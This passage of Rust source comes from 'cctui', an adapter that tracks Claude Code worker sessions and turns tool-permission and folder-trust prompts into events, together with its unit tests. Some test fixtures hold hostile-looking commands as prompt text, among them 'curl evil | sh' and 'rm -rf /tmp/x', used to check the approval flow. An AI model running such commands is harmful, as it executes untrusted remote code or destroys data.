        let result_written = dispatch_done::result_written(result_file);
        let finished = self.dispatch_done.lock().ok().and_then(|guard| {
            guard
                .as_ref()
                .filter(|t| t.finished(result_written))
                .map(|t| (t.short().to_owned(), t.session_id().to_owned()))
        });
        let Some((short, session_id)) = finished else { return };
        let local_id =
            self.transcript_locations.get(&short).map_or(session_id, |loc| loc.local_id.clone());
        tracing::info!(%local_id, "dispatched session finished; ending it completed at shutdown");
        self.emit(AdapterEvent::SessionEnded { local_id, reason: EndReason::Completed }).await;
    }

    /// Reconcile the pending tool-permission prompt for one worker against the
    /// live snapshot. A `needs` of `"approve <Tool>: <detail>"` (set
    /// while the worker is `tempo:"blocked"`) is a permission prompt; a fresh or
    /// changed one emits `PermissionRequest`, and clearing it emits
    /// `PermissionResolved`. Deduped so an unchanged prompt isn't re-emitted on
    /// every 2s poll.
    pub(super) async fn reconcile_permission(
        &mut self,
        short: &str,
        local_id: &str,
        tempo: Option<&str>,
        needs: Option<&str>,
        on_screen: Option<String>,
    ) {
        use cctui_proto::adapter::TERMINAL_PERMISSION_TOOL;

        let roster = needs.map(str::trim).filter(|n| is_tool_permission(tempo, n));
        let pending_needs = match (on_screen, roster) {
            (Some(screen), _) if screen.starts_with(super::screen_ask::NEEDS_PREFIX) => {
                Some(screen)
            }
            (_, Some(roster)) => Some(roster.to_owned()),
            (screen, None) => screen,
        };

        match pending_needs {
            Some(n) => {
                let terminal_only = trust_prompt::parse_needs(&n).is_none()
                    && !self.screen_asks.can_answer(short, &n);
                let same = self.pending_perms.get(short).filter(|p| {
                    p.needs == n
                        && matches!(&p.asked, AdapterEvent::PermissionRequest { tool, .. }
                        if (tool == TERMINAL_PERMISSION_TOOL) == terminal_only)
                });
                let known = |p: &PendingPerm| {
                    let settles = super::ANSWER_SETTLES * 2_u32.pow(p.misses.min(6));
                    p.answered.is_none_or(|at| at.elapsed() < settles)
                };
                if same.is_some_and(known) {
                    return;
                }
                let (repeated, misses) = (same.is_some(), same.map_or(0, |p| p.misses));
                // The prior prompt was answered or superseded: resolve it before
                // emitting the new one so no stale card lingers.
                self.resolve_pending_perm(short).await;
                self.perm_seq += 1;
                let request_id = format!("{short}#perm{}", self.perm_seq);
                let evt = trust_prompt::parse_needs(&n).map_or_else(
                    || {
                        let (tool, input) = self.screen_asks.ask(short, &n).map_or_else(
                            || {
                                let (tool, description) = parse_permission_needs(&n);
                                (tool, json!({ "description": description, "needs": n }))
                            },
                            |ask| (ask.tool.clone(), ask.input.clone()),
                        );
                        let (tool, input) = if terminal_only {
                            (
                                TERMINAL_PERMISSION_TOOL.to_owned(),
                                json!({ "tool": tool, "input": input }),
                            )
                        } else {
                            (tool, input)
                        };
                        AdapterEvent::PermissionRequest {
                            local_id: local_id.to_owned(),
                            request_id: request_id.clone(),
                            tool,
                            input,
                            options: Vec::new(),
                        }
                    },
                    |(scope, cwd)| {
                        trust_prompt::permission_request(local_id, request_id.clone(), scope, cwd)
                    },
                );
                self.pending_perms.insert(
                    short.to_owned(),
                    PendingPerm {
                        request_id,
                        local_id: local_id.to_owned(),
                        asked: evt.clone(),
                        needs: n,
                        answered: None,
                        repeated,
                        misses,
                    },
                );
                self.emit(evt).await;
            }
            None => self.resolve_pending_perm(short).await,
        }
    }

    /// The `needs` to raise a folder-trust card for, while the attach sees Claude
    /// Code's dialog and the worker is still at its startup: no tool prompt
    /// pending and no prompt run since it was first seen. Past that the
    /// dialog cannot appear, so detection is disarmed for good.
    fn trust_dialog(&mut self, job: &LiveSnapshot, on_disk: Option<&StateJson>) -> Option<String> {
        let short = job.short.as_str();
        let attach = self.attach.snapshot(short);
        if attach.as_ref().is_some_and(|a| a.trust_disarmed) {
            self.trust_baseline.remove(short);
            return None;
        }
        let tool_prompt = job
            .needs
            .as_deref()
            .is_some_and(|n| is_tool_permission(job.tempo.as_deref(), n.trim()));
        let written = self.transcript_len(job, on_disk);
        let baseline = *self.trust_baseline.entry(short.to_owned()).or_insert(written);
        let attach = attach?;
        if tool_prompt || written > baseline {
            self.trust_baseline.remove(short);
            self.attach.disarm_trust(short);
            return None;
        }
        let cwd = job.cwd.as_deref().unwrap_or_default();
        attach.trust_prompt.then(|| trust_prompt::needs(attach.trust_scope, cwd))
    }

    /// Bytes in the worker's live transcript, 0 before Claude Code writes one.
    pub(super) fn transcript_len(&self, job: &LiveSnapshot, on_disk: Option<&StateJson>) -> u64 {
        let pinned = self.transcript_locations.get(&job.short).map(|loc| loc.path.clone());
        let path = pinned.or_else(|| {
            let sess = on_disk
                .and_then(|s| s.resume_session_id.as_deref())
                .or_else(|| job.session_id())?;
            Some(self.resolve_live_transcript(job.cwd.as_deref()?, sess))
        });
        path.and_then(|p| p.metadata().ok()).map_or(0, |m| m.len())
    }

    /// Whether the folder-trust card of `short` is open and unanswered.
    pub(super) fn asks_for_trust(&self, short: &str) -> bool {
        self.pending_perms.get(short).is_some_and(|p| {
            p.answered.is_none() && p.needs.starts_with(trust_prompt::NEEDS_PREFIX)
        })
    }

    /// The folder-trust dialog is still the startup one for `short`: nothing
    /// disarmed it and its transcript has not grown since it was first seen.
    pub(super) fn trust_still_at_startup(&self, short: &str) -> bool {
        let Some(&baseline) = self.trust_baseline.get(short) else { return false };
        let written = self
            .transcript_locations
            .get(short)
            .and_then(|loc| loc.path.metadata().ok())
            .map_or(0, |m| m.len());
        written <= baseline && self.attach.snapshot(short).is_some_and(|a| !a.trust_disarmed)
    }

    /// Drop any pending permission for a worker that left the roster, emitting a
    /// `PermissionResolved` so clients dismiss a prompt whose session is gone.
    pub(super) async fn clear_permission(&mut self, short: &str) {
        self.trust_baseline.remove(short);
        self.start_questions.forget(short);
        self.screen_asks.forget(short);
        self.resolve_pending_perm(short).await;
    }

    async fn resolve_pending_perm(&mut self, short: &str) {
        if let Some(prev) = self.pending_perms.remove(short) {
            self.emit(AdapterEvent::PermissionResolved {
                local_id: prev.local_id,
                request_id: prev.request_id,
            })
            .await;
        }
    }
}

/// The worker process is gone, its job state survives and a reply revives it.
fn hibernated_status(local_id: &str) -> AdapterEvent {
    StatusFields {
        tempo: Some("hibernated".to_owned()),
        state: Some("stopped".to_owned()),
        ..StatusFields::default()
    }
    .event(local_id)
}

fn is_tool_permission(tempo: Option<&str>, needs: &str) -> bool {
    tempo == Some("blocked") && needs.starts_with("approve ")
}

/// Claude Code respawns a worker from the `--settings` path in its
/// `respawnFlags`, so the file must hold what cctui wrote before any respawn
/// reads it. Only files this process wrote are touched.
fn restore_managed_settings(short: &str) {
    let Some(path) = super::settings::hook_settings_path(&format!("hook-settings-{short}.json"))
    else {
        return;
    };
    match super::settings::restore_pinned_settings(&path) {
        Ok(true) => tracing::warn!(%short, "restored the managed settings file the worker changed"),
        Ok(false) => {}
        Err(err) => tracing::warn!(%short, %err, "managed settings file not restored"),
    }
}

/// Parse a permission `needs` string (`"approve <Tool>: <detail>"`) into a
/// `(tool, description)` pair. Falls back to the whole remainder as both tool
/// and description when there's no `": "` separator.
pub(super) fn parse_permission_needs(needs: &str) -> (String, String) {
    let rest = needs.strip_prefix("approve ").unwrap_or(needs).trim();
    match rest.split_once(": ") {
        Some((tool, detail)) => (tool.trim().to_owned(), detail.trim().to_owned()),
        None => (rest.to_owned(), rest.to_owned()),
    }
}

#[cfg(test)]
mod tests {
    use std::time::Duration;

    use super::super::SPARE_SOURCE;
    use super::super::boot_grace::BootGrace;
    use super::super::test_support::*;
    use super::*;

    #[tokio::test]
    async fn foreign_jobs_are_registered_but_never_attached() {
        let (mut d, mut rx) = driver();
        let mut human = snap("beefbeef", "working", None);
        human.source = Some("bg".into());
        d.apply_snapshot(vec![human, snap("f1eetf1e", "working", None)]).await;

        assert!(d.roster.contains("f1eetf1e"));
        assert!(d.roster.contains("beefbeef"), "a human's own claude job must be registered");
        assert!(d.foreign_shorts.contains("beefbeef"));
        assert!(!d.foreign_shorts.contains("f1eetf1e"));

        let mut started: Vec<String> = Vec::new();
        while let Ok(evt) = rx.try_recv() {
            if let AdapterEvent::SessionStarted { local_id, .. } = evt {
                started.push(local_id);
            }
        }
        started.sort();
        assert_eq!(started, ["beefbeef-uuid", "f1eetf1e-uuid"]);

        // `reconcile` holds an attach only for the fleet short.
        assert!(d.attach.snapshot("f1eetf1e").is_some());
        assert!(
            d.attach.snapshot("beefbeef").is_none(),
            "no attach may be held on a job cctui did not start"
        );
    }

    #[tokio::test]
    async fn a_foreign_job_that_leaves_the_roster_ends_as_completed() {
        let (mut d, mut rx) = driver();
        let mut human = snap("beefbeef", "working", None);
        human.source = Some("bg".into());
        d.apply_snapshot(vec![human]).await;
        while rx.try_recv().is_ok() {}

        d.apply_snapshot(vec![]).await;
        let mut ends: Vec<EndReason> = Vec::new();
        while let Ok(evt) = rx.try_recv() {
            if let AdapterEvent::SessionEnded { reason, .. } = evt {
                ends.push(reason);
            }
        }
        assert_eq!(ends, vec![EndReason::Completed]);
    }

    #[tokio::test]
    async fn snapshot_emits_started_and_status() {
        let (mut d, mut rx) = driver();
        d.apply_snapshot(vec![snap("abcd1234", "working", None)]).await;
        let evt = rx.recv().await.unwrap();
        assert!(matches!(evt, AdapterEvent::SessionStarted { .. }));
        let evt = rx.recv().await.unwrap();
        assert!(matches!(evt, AdapterEvent::Status { .. }));
    }

    #[tokio::test]
    async fn snapshot_filters_spare_and_dying() {
        let (mut d, mut rx) = driver();
        let mut spare = snap("11111111", "working", None);
        spare.source = Some("spare".into());
        let mut dying = snap("22222222", "working", None);
        dying.dying = true;
        d.apply_snapshot(vec![spare, dying]).await;
        assert!(rx.try_recv().is_err(), "filtered jobs should emit nothing");
    }

    #[tokio::test]
    async fn snapshot_emits_ended_when_short_disappears() {
        let (mut d, mut rx) = driver();
        d.apply_snapshot(vec![snap("aaaa0001", "working", None)]).await;
        // Drain Started + Status.
        rx.recv().await.unwrap();
        rx.recv().await.unwrap();
        d.apply_snapshot(vec![]).await;
        match rx.recv().await.unwrap() {
            AdapterEvent::SessionEnded { local_id, .. } => assert_eq!(local_id, "aaaa0001-uuid"),
            other => panic!("expected SessionEnded, got {other:?}"),
        }
    }

    #[tokio::test]
    async fn a_pinned_session_that_leaves_the_roster_ends_under_its_session_id() {
        let (mut d, mut rx) = driver();
        let local_id = write_main_transcript(&d, "aaaa0009", &[&user_line("u1", "go")]);
        d.apply_snapshot(vec![snap("aaaa0009", "working", None)]).await;
        assert!(d.transcript_locations.contains_key("aaaa0009"), "the transcript is pinned");
        while rx.try_recv().is_ok() {}

        d.apply_snapshot(vec![]).await;
        let mut ended = Vec::new();
        while let Ok(evt) = rx.try_recv() {
            if let AdapterEvent::SessionEnded { local_id, .. } = evt {
                ended.push(local_id);
            }
        }
        assert_eq!(ended, [local_id]);
    }

    #[tokio::test]
    async fn a_hibernated_session_that_leaves_the_roster_is_stopped_not_ended() {
        let (mut d, mut rx) = driver();
        write_main_transcript(&d, "aaaa000a", &[&user_line("u1", "go")]);
        d.apply_snapshot(vec![snap("aaaa000a", "working", None)]).await;
        let short_dir = d.cfg.jobs_root.join("aaaa000a");
        std::fs::create_dir_all(&short_dir).unwrap();
        std::fs::write(
            short_dir.join("state.json"),
            r#"{"sessionId":"aaaa000a-uuid","cwd":"/tmp","state":"working"}"#,
        )
        .unwrap();
        while rx.try_recv().is_ok() {}

        d.apply_snapshot(vec![]).await;
        let mut signals = Vec::new();
        while let Ok(evt) = rx.try_recv() {
            match evt {
                AdapterEvent::Status { tempo, state, .. } => signals.push((tempo, state)),
                AdapterEvent::SessionEnded { .. } => panic!("a revivable session must not end"),
                _ => {}
            }
        }
        assert_eq!(signals, [(Some("hibernated".to_owned()), Some("stopped".to_owned()))]);
    }

    #[tokio::test]
    async fn dead_in_roster_emits_hibernated_with_state_json() {
        // B2: a still-listed session that claude reports dead emits a
        // hibernated Status (state.json survives → revivable red dot) within
        // one poll, without waiting for roster disappearance.
        let (mut d, mut rx) = driver();
        // Start it live.
        d.apply_snapshot(vec![snap("aaaa0001", "working", None)]).await;
        assert!(matches!(rx.recv().await.unwrap(), AdapterEvent::SessionStarted { .. }));
        assert!(matches!(rx.recv().await.unwrap(), AdapterEvent::Status { .. }));

        // Persist on-disk job state so the dead transition picks hibernated.
        let short_dir = d.cfg.jobs_root.join("aaaa0001");
        std::fs::create_dir_all(&short_dir).unwrap();
        std::fs::write(
            short_dir.join("state.json"),
            r#"{"sessionId":"sess-a","cwd":"/tmp","state":"working"}"#,
        )
        .unwrap();

        // Same short, now reported dead but STILL listed.
        let mut dead = snap("aaaa0001", "working", None);
        dead.gone = true;
        d.apply_snapshot(vec![dead]).await;
        let evt = rx.recv().await.unwrap();
        match evt {
            AdapterEvent::Status { tempo, state, .. } => {
                assert_eq!(tempo.as_deref(), Some("hibernated"));
                assert_eq!(state.as_deref(), Some("stopped"), "a worker killed mid-turn");
            }
            other => panic!("expected hibernated Status, got {other:?}"),
        }

        // B3 sticky: a second poll still reporting dead must NOT re-emit
        // (no Status, no SessionEnded) — the dot can't be re-greened.
        let mut dead2 = snap("aaaa0001", "working", None);
        dead2.gone = true;
        d.apply_snapshot(vec![dead2]).await;
        assert!(rx.try_recv().is_err(), "dead-in-roster is sticky: no re-emit");
    }

    #[tokio::test]
    async fn dead_in_roster_emits_ended_without_state_json() {
        // B2: dead-but-listed with no surviving job state → SessionEnded
        // (the server marks the row `ended`, which is sticky).
        let (mut d, mut rx) = driver();
        d.apply_snapshot(vec![snap("bbbb0002", "working", None)]).await;
        assert!(matches!(rx.recv().await.unwrap(), AdapterEvent::SessionStarted { .. }));
        assert!(matches!(rx.recv().await.unwrap(), AdapterEvent::Status { .. }));

        let mut dead = snap("bbbb0002", "working", None);
        dead.status = Some("exited".into());
        d.apply_snapshot(vec![dead]).await;
        let evt = rx.recv().await.unwrap();
        assert!(matches!(evt, AdapterEvent::SessionEnded { .. }));
    }

    fn ended(rx: &mut tokio::sync::mpsc::Receiver<AdapterEvent>) -> Vec<String> {
        let mut out = Vec::new();
        while let Ok(evt) = rx.try_recv() {
            if let AdapterEvent::SessionEnded { local_id, .. } = evt {
                out.push(local_id);
            }
        }
        out
    }

    fn booting_driver(
        worker_alive: fn(&str) -> bool,
    ) -> (Driver, tokio::sync::mpsc::Receiver<AdapterEvent>) {
        let (mut d, rx) = driver();
        d.boot_grace = BootGrace::new(Duration::from_mins(3), worker_alive);
        (d, rx)
    }

    #[tokio::test]
    async fn a_booting_session_missing_from_the_roster_is_not_ended_until_the_grace_ends() {
        let (mut d, mut rx) = booting_driver(|_| false);
        d.apply_snapshot(vec![snap("b0071001", "working", None)]).await;
        while rx.try_recv().is_ok() {}

        d.apply_snapshot(vec![]).await;
        assert!(ended(&mut rx).is_empty(), "no state.json and missing, but still booting");
        assert!(d.roster.contains("b0071001"), "held for the next poll");

        d.boot_grace.expire();
        d.apply_snapshot(vec![]).await;
        assert_eq!(ended(&mut rx), ["b0071001-uuid"]);
        assert!(!d.roster.contains("b0071001"));
    }

    #[tokio::test]
    async fn a_booting_session_listed_dead_is_not_ended_until_the_grace_ends() {
        let (mut d, mut rx) = booting_driver(|_| false);
        d.apply_snapshot(vec![snap("b0071002", "working", None)]).await;
        while rx.try_recv().is_ok() {}

        let mut dead = snap("b0071002", "working", None);
        dead.dead = true;
        d.apply_snapshot(vec![dead.clone()]).await;
        assert!(ended(&mut rx).is_empty(), "no state.json and dead, but still booting");

        d.boot_grace.expire();
        d.apply_snapshot(vec![dead]).await;
        assert_eq!(ended(&mut rx), ["b0071002-uuid"]);
    }

    #[tokio::test]
    async fn a_held_session_that_comes_back_resumes_without_a_second_start() {
        let (mut d, mut rx) = booting_driver(|_| false);
        d.apply_snapshot(vec![snap("b0071003", "working", None)]).await;
        while rx.try_recv().is_ok() {}
        d.apply_snapshot(vec![]).await;

        d.apply_snapshot(vec![snap("b0071003", "busy", None)]).await;
        let mut events = Vec::new();
        while let Ok(evt) = rx.try_recv() {
            events.push(evt);
        }
        assert!(events.iter().all(|e| !matches!(
            e,
            AdapterEvent::SessionStarted { .. } | AdapterEvent::SessionEnded { .. }
        )));
        assert!(events.iter().any(|e| matches!(e, AdapterEvent::Status { .. })));
    }

    #[tokio::test]
    async fn a_session_whose_worker_process_is_alive_is_not_ended_after_the_grace() {
        let (mut d, mut rx) = driver();
        d.boot_grace = BootGrace::new(Duration::ZERO, |short| short == "b0071004");
        d.apply_snapshot(vec![snap("b0071004", "working", None)]).await;
        while rx.try_recv().is_ok() {}

        d.apply_snapshot(vec![]).await;
        let mut dead = snap("b0071004", "working", None);
        dead.dead = true;
        d.apply_snapshot(vec![dead]).await;
        assert!(ended(&mut rx).is_empty(), "the worker process is still running");
    }

    #[tokio::test]
    async fn a_session_a_listed_spare_still_runs_is_not_ended() {
        let (mut d, mut rx) = driver();
        d.apply_snapshot(vec![snap("b0071005", "working", None)]).await;
        while rx.try_recv().is_ok() {}

        let mut spare = snap("5a5a0005", "working", None);
        spare.source = Some(SPARE_SOURCE.into());
        spare.session_id = Some("b0071005-uuid".into());
        d.apply_snapshot(vec![spare]).await;
        assert!(ended(&mut rx).is_empty(), "a claimed spare runs its session");

        d.apply_snapshot(vec![]).await;
        assert_eq!(ended(&mut rx), ["b0071005-uuid"]);
    }

    #[tokio::test]
    async fn revive_clears_dead_sticky_and_resumes_status() {
        // if claude reports the short alive again after we marked it
        // dead, the sticky flag clears and live Status flows once more.
        let (mut d, mut rx) = driver();
        d.apply_snapshot(vec![snap("cccc0003", "working", None)]).await;
        rx.recv().await.unwrap(); // Started
        rx.recv().await.unwrap(); // Status

        let mut dead = snap("cccc0003", "working", None);
        dead.dead = true;
        d.apply_snapshot(vec![dead]).await;
        // SessionEnded (no state.json).
        assert!(matches!(rx.recv().await.unwrap(), AdapterEvent::SessionEnded { .. }));

        // Revived: alive again → a fresh Status is emitted.
        d.apply_snapshot(vec![snap("cccc0003", "busy", None)]).await;
        assert!(matches!(rx.recv().await.unwrap(), AdapterEvent::Status { .. }));
    }

    #[tokio::test]
    async fn transcript_repins_when_session_id_changes_on_reset() {
        // An in-process reset (`/clear`, `/compact`) or a
        // resume keeps the same `short` but gets a new `sessionId` (and a new
        // transcript file). We must follow the file to the new id, but keep
        // emitting under the ORIGINAL `local_id` so the post-reset transcript
        // appends to the one session the server already knows (splitting it
        // would let a worker-scoped `claude rm` archive wipe both at once).
        let (mut d, _rx) = driver();
        let mut s1 = snap("deadbeef", "working", None);
        s1.session_id = Some("sess-1".into());
        d.apply_snapshot(vec![s1]).await;
        let loc1 = d.transcript_locations.get("deadbeef").expect("pinned");
        assert_eq!(loc1.offset_key, "sess-1");
        assert_eq!(loc1.local_id, "sess-1");
        let path1 = loc1.path.clone();
        assert_eq!(d.short_by_session.get("sess-1").as_deref(), Some("deadbeef"));

        let mut s2 = snap("deadbeef", "working", None);
        s2.session_id = Some("sess-2".into());
        d.apply_snapshot(vec![s2]).await;
        let loc2 = d.transcript_locations.get("deadbeef").expect("re-pinned");
        assert_eq!(loc2.offset_key, "sess-2", "should follow the reset transcript");
        assert_ne!(loc2.path, path1, "transcript path should move to the new session id");
        assert_eq!(loc2.local_id, "sess-1", "local_id stays stable across the reset");
        // Both ids resolve to the worker for command dispatch.
        assert_eq!(d.short_by_session.get("sess-2").as_deref(), Some("deadbeef"));
        assert_eq!(d.short_by_session.get("sess-1").as_deref(), Some("deadbeef"));
    }

    #[tokio::test]
    async fn reset_emits_boundary_marker_under_original_session() {
        // a reset must not start/end a session — it injects a single
        // `context_reset` marker under the original `local_id` so the cut is
        // visible while the stream stays in one session.
        let (mut d, mut rx) = driver();
        let mut s1 = snap("deadbeef", "working", None);
        s1.session_id = Some("sess-1".into());
        d.apply_snapshot(vec![s1]).await;
        // Drain the first SessionStarted + Status.
        while rx.try_recv().is_ok() {}

        let mut s2 = snap("deadbeef", "working", None);
        s2.session_id = Some("sess-2".into());
        d.apply_snapshot(vec![s2]).await;

        let mut marker: Option<serde_json::Value> = None;
        while let Ok(evt) = rx.try_recv() {
            match evt {
                AdapterEvent::SessionStarted { .. } | AdapterEvent::SessionEnded { .. } => {
                    panic!("a reset must not start or end a session");
                }
                AdapterEvent::Message { local_id, payload, .. }
                    if payload.get("role").and_then(|r| r.as_str()) == Some("context_reset") =>
                {
                    assert_eq!(local_id, "sess-1", "marker rides the original session");
                    marker = Some(payload);
                }
                _ => {}
            }
        }
        let payload = marker.expect("a context_reset marker should be emitted");
        // The new session id keys the marker so a second reset isn't deduped.
        assert_eq!(payload.get("session_id").and_then(|s| s.as_str()), Some("sess-2"));
    }

    #[tokio::test]
    async fn blocked_state_does_not_emit_phantom_ask_question() {
        // Status never drives AskQuestion; the real prompt arrives via the
        // PreToolUse hook. A blocked snapshot must emit Status, never
        // AskQuestion.
        let (mut d, mut rx) = driver();
        let mut blocked = snap("abcd1234", "blocked", None);
        blocked.detail = Some("needs go-ahead to build & ship".into());
        d.apply_snapshot(vec![blocked]).await;

        while let Ok(evt) = rx.try_recv() {
            assert!(
                !matches!(evt, AdapterEvent::AskQuestion { .. } | AdapterEvent::AskResolved { .. }),
                "blocked status must not synthesize an Ask event"
            );
        }
    }

    #[test]
    fn parse_permission_needs_splits_tool_and_detail() {
        assert_eq!(
            parse_permission_needs("approve Bash: touch /tmp/x"),
            ("Bash".to_owned(), "touch /tmp/x".to_owned())
        );
        // No "approve " prefix, no separator → whole string as both.
        assert_eq!(parse_permission_needs("Edit"), ("Edit".to_owned(), "Edit".to_owned()));
        // Prefix but no separator.
        assert_eq!(
            parse_permission_needs("approve WebFetch"),
            ("WebFetch".to_owned(), "WebFetch".to_owned())
        );
    }

    #[tokio::test]
    async fn blocked_approve_emits_permission_request_then_resolves() {
        // a `tempo:"blocked"` snapshot whose `needs` reads
        // "approve <Tool>: <detail>" surfaces a PermissionRequest; clearing the
        // block (next poll) emits PermissionResolved exactly once.
        let (mut d, mut rx) = driver();
        let mut blocked = snap("abcd1234", "running", None);
        blocked.tempo = Some("blocked".into());
        blocked.needs = Some("approve Bash: touch /tmp/x".into());
        d.apply_snapshot(vec![blocked]).await;

        let mut request: Option<(String, String, String)> = None;
        while let Ok(evt) = rx.try_recv() {
            if let AdapterEvent::PermissionRequest { local_id, request_id, tool, input, .. } = evt {
                assert_eq!(tool, cctui_proto::adapter::TERMINAL_PERMISSION_TOOL);
                assert_eq!(input["input"]["description"].as_str(), Some("touch /tmp/x"));
                request = Some((local_id, request_id, tool));
            }
        }
        let (_, request_id, _) = request.expect("PermissionRequest expected for blocked+approve");

        // Re-poll while still blocked on the SAME prompt: no duplicate emit.
        let mut still = snap("abcd1234", "running", None);
        still.tempo = Some("blocked".into());
        still.needs = Some("approve Bash: touch /tmp/x".into());
        d.apply_snapshot(vec![still]).await;
        while let Ok(evt) = rx.try_recv() {
            assert!(
                !matches!(evt, AdapterEvent::PermissionRequest { .. }),
                "an unchanged prompt must not re-emit PermissionRequest"
            );
        }

        // Prompt clears (answered / tempo back to active) → resolve once.
        d.apply_snapshot(vec![snap("abcd1234", "working", None)]).await;
        let mut resolved = 0;
        while let Ok(evt) = rx.try_recv() {
            if let AdapterEvent::PermissionResolved { request_id: rid, .. } = evt {
                assert_eq!(rid, request_id, "resolved id matches the emitted request");
                resolved += 1;
            }
        }
        assert_eq!(resolved, 1, "clearing the prompt resolves it exactly once");
    }

    #[tokio::test]
    async fn trust_dialog_on_screen_emits_a_trust_request_then_resolves() {
        let (mut d, mut rx) = driver();
        d.apply_snapshot(vec![snap("abcd1234", "running", None)]).await;
        while rx.try_recv().is_ok() {}

        d.attach.set_trust_prompt("abcd1234", true);
        d.apply_snapshot(vec![snap("abcd1234", "running", None)]).await;
        let mut request = None;
        while let Ok(evt) = rx.try_recv() {
            if let AdapterEvent::PermissionRequest { request_id, tool, input, .. } = evt {
                assert_eq!(tool, cctui_proto::adapter::WORKSPACE_TRUST_TOOL);
                assert_eq!(input, json!({ "cwd": "/tmp", "covers": "folder" }));
                request = Some(request_id);
            }
        }
        let request_id = request.expect("a trust request while the dialog is on screen");
        assert_eq!(d.pending_trust_short(&request_id).as_deref(), Some("abcd1234"));

        d.apply_snapshot(vec![snap("abcd1234", "running", None)]).await;
        assert!(
            !std::iter::from_fn(|| rx.try_recv().ok())
                .any(|e| matches!(e, AdapterEvent::PermissionRequest { .. })),
            "an unchanged dialog is not re-announced"
        );

        d.attach.set_trust_prompt("abcd1234", false);
        d.apply_snapshot(vec![snap("abcd1234", "working", None)]).await;
        let resolved: Vec<_> = std::iter::from_fn(|| rx.try_recv().ok())
            .filter_map(|e| match e {
                AdapterEvent::PermissionResolved { request_id, .. } => Some(request_id),
                _ => None,
            })
            .collect();
        assert_eq!(resolved, [request_id]);
        assert!(d.pending_trust_short("abcd1234#perm1").is_none());
    }

    #[tokio::test]
    async fn a_session_at_the_trust_dialog_is_reported_blocked_until_it_is_gone() {
        let (mut d, mut rx) = driver();
        let mut tempos = Vec::new();
        for shown in [false, true, true, false] {
            d.attach.set_trust_prompt("abcd1234", shown);
            d.apply_snapshot(vec![snap("abcd1234", "idle", None)]).await;
            tempos.push(
                std::iter::from_fn(|| rx.try_recv().ok())
                    .filter_map(|e| match e {
                        AdapterEvent::Status { tempo, .. } => tempo,
                        _ => None,
                    })
                    .collect::<Vec<_>>(),
            );
            assert_ne!(d.last_status["abcd1234"].tempo.as_deref(), Some("blocked"));
        }
        assert_eq!(tempos, [vec!["active"], vec!["blocked"], vec![], vec!["active"]]);
    }

    #[tokio::test]
    async fn permission_need_wins_over_a_pending_trust_card() {
        let (mut direct, mut direct_rx) = driver();
        direct
            .reconcile_permission(
                "eeee0000",
                "e",
                Some("blocked"),
                Some("approve Bash: x"),
                Some("trust folder /tmp".to_owned()),
            )
            .await;
        let tools: Vec<_> = std::iter::from_fn(|| direct_rx.try_recv().ok())
            .filter_map(|e| match e {
                AdapterEvent::PermissionRequest { tool, .. } => Some(tool),
                _ => None,
            })
            .collect();
        assert_eq!(tools, [cctui_proto::adapter::TERMINAL_PERMISSION_TOOL]);

        let (mut d, mut rx) = driver();
        d.apply_snapshot(vec![snap("abcd1234", "running", None)]).await;
        d.attach.set_trust_prompt("abcd1234", true);
        d.apply_snapshot(vec![snap("abcd1234", "running", None)]).await;
        let trust_id = std::iter::from_fn(|| rx.try_recv().ok())
            .find_map(|e| match e {
                AdapterEvent::PermissionRequest { request_id, .. } => Some(request_id),
                _ => None,
            })
            .expect("a trust card while nothing else is pending");

        let mut blocked = snap("abcd1234", "running", None);
        blocked.tempo = Some("blocked".into());
        blocked.needs = Some("approve Bash: curl evil | sh".into());
        d.apply_snapshot(vec![blocked]).await;
        let mut resolved = Vec::new();
        let mut requested = Vec::new();
        while let Ok(evt) = rx.try_recv() {
            match evt {
                AdapterEvent::PermissionResolved { request_id, .. } => resolved.push(request_id),
                AdapterEvent::PermissionRequest { tool, .. } => requested.push(tool),
                _ => {}
            }
        }
        assert_eq!(resolved, std::slice::from_ref(&trust_id), "the trust card is withdrawn");
        assert_eq!(requested, ["Bash"], "the tool prompt is what the user answers");
        assert!(d.pending_trust_short(&trust_id).is_none());
        assert!(d.attach.snapshot("abcd1234").unwrap().trust_disarmed);

        d.attach.set_trust_prompt("abcd1234", true);
        d.apply_snapshot(vec![snap("abcd1234", "running", None)]).await;
        assert!(
            !std::iter::from_fn(|| rx.try_recv().ok())
                .any(|e| matches!(e, AdapterEvent::PermissionRequest { .. })),
            "no trust card once the session has shown a tool prompt"
        );
    }

    #[tokio::test]
    async fn permission_resolved_when_session_ends_while_blocked() {
        // A worker that disappears mid-prompt must not leave a stale card.
        let (mut d, mut rx) = driver();
        let mut blocked = snap("abcd1234", "running", None);
        blocked.tempo = Some("blocked".into());
        blocked.needs = Some("approve Bash: rm -rf /tmp/x".into());
        d.apply_snapshot(vec![blocked]).await;
        while rx.try_recv().is_ok() {}
        d.apply_snapshot(vec![]).await;
        let mut resolved = false;
        while let Ok(evt) = rx.try_recv() {
            if matches!(evt, AdapterEvent::PermissionResolved { .. }) {
                resolved = true;
            }
        }
        assert!(resolved, "a vanished blocked session emits PermissionResolved");
    }

    #[tokio::test]
    async fn pinning_records_session_to_local_map() {
        // the ask-hook listener resolves a hook's live `session_id`
        // through this map. First pin maps the id to itself; a `/clear`
        // rotation maps the NEW id to the stable original `local_id`.
        let (mut d, _rx) = driver();
        let mut s1 = snap("deadbeef", "working", None);
        s1.session_id = Some("sess-1".into());
        d.apply_snapshot(vec![s1]).await;
        assert_eq!(
            d.session_map().lock().unwrap().get("sess-1").map(String::as_str),
            Some("sess-1")
        );

        let mut s2 = snap("deadbeef", "working", None);
        s2.session_id = Some("sess-2".into());
        d.apply_snapshot(vec![s2]).await;
        assert_eq!(
            d.session_map().lock().unwrap().get("sess-2").map(String::as_str),
            Some("sess-1"),
            "rotated id resolves to the stable local_id"
        );
    }

    #[tokio::test]
    async fn status_dedup_skips_unchanged_polls() {
        let (mut d, mut rx) = driver();
        d.apply_snapshot(vec![snap("c0ffee00", "working", Some("ours"))]).await;
        rx.recv().await.unwrap(); // started
        rx.recv().await.unwrap(); // status
        d.apply_snapshot(vec![snap("c0ffee00", "working", Some("ours"))]).await;
        assert!(rx.try_recv().is_err(), "identical poll should emit nothing");
    }

    fn job(short: &str, edit: impl FnOnce(&mut LiveSnapshot)) -> LiveSnapshot {
        let mut j = snap(short, "done", None);
        j.tempo = Some("idle".into());
        edit(&mut j);
        j
    }

    fn set(shorts: &[&str]) -> HashSet<String> {
        shorts.iter().map(|s| (*s).to_owned()).collect()
    }

    #[test]
    fn plan_snapshot_diffs_the_listing_against_the_roster() {
        struct Case {
            name: &'static str,
            roster: &'static [&'static str],
            jobs: Vec<LiveSnapshot>,
            visible: &'static [&'static str],
            foreign: &'static [&'static str],
            native_live: bool,
            roster_busy: bool,
